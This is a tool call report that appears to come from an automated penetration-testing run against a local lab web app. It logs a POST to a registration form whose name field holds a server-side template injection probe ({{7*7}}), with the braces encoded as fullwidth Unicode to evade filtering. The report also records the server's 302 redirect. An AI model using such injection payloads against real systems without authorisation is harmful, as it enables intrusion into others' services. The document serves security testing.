# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: post_step1_unicode_ssti
- **Call ID**: 3IxDLTtcpIFuq1vxj9ZLUS87Wvd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: csrfmiddlewaretoken=4ROFmR5N8CcuvSOvhCqCv8faBc6svfL20BHxywmWLsvBX2Z6SCcZcuNxdKCbj4w9&name=%EF%BD%9B%EF%BD%9B7*7%EF%BD%9D%EF%BD%9D&password=TestPassword123
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=6U32mPrjN0thCklLLaWxRwIxMIGTYZVh
    Referer: http://127.0.0.1:32831/accounts/register/step1/
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32831/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/accounts/register/step1/)
[info] request packet (529 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=6U32mPrjN0thCklLLaWxRwIxMIGTYZVh
Referer: http://127.0.0.1:32831/accounts/register/step1/
Content-Length: 154

csrfmiddlewaretoken=4ROFmR5N8CcuvSOvhCqCv8faBc6svfL20BHxywmWLsvBX2Z6SCcZcuNxdKCbj4w9&name=%EF%BD%9B%EF%BD%9B7*7%EF%BD%9D%EF%BD%9D&password=TestPassword123
[info] remote 127.0.0.1:32831 is open
[info] dns: 210ns, connect: 172.414µs, server: 17.801888ms, total: 19.027326ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:529] saved to /home/djx/yakit-projects/temp/http-request-3828373060.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-979342525.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 12:21:10 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=obs5tg3r782juadg33gci5hosl3t0f77; expires=Fri, 04 Dec 2026 12:21:10 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
